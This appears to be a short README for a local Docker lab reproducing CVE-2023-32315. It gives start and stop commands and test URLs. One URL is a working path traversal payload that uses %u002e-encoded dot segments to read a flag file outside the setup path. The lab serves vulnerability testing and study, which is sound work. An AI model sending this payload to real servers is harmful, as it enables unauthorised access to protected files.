# Paper of the CVE
https://nvd.nist.gov/vuln/detail/CVE-2023-32315

# Start and build the PoC
docker compose up --build -d

# Stop and delete the PoC
docker compose down -v

# Test URLs

## Normal behavior
http://localhost:9090/ (redirect to admin login page, or setup page if not configured)

## Path traversal, reading file in admin folder
http://localhost:9090/setup/setup-s/%u002e%u002e/%u002e%u002e/flag.txt
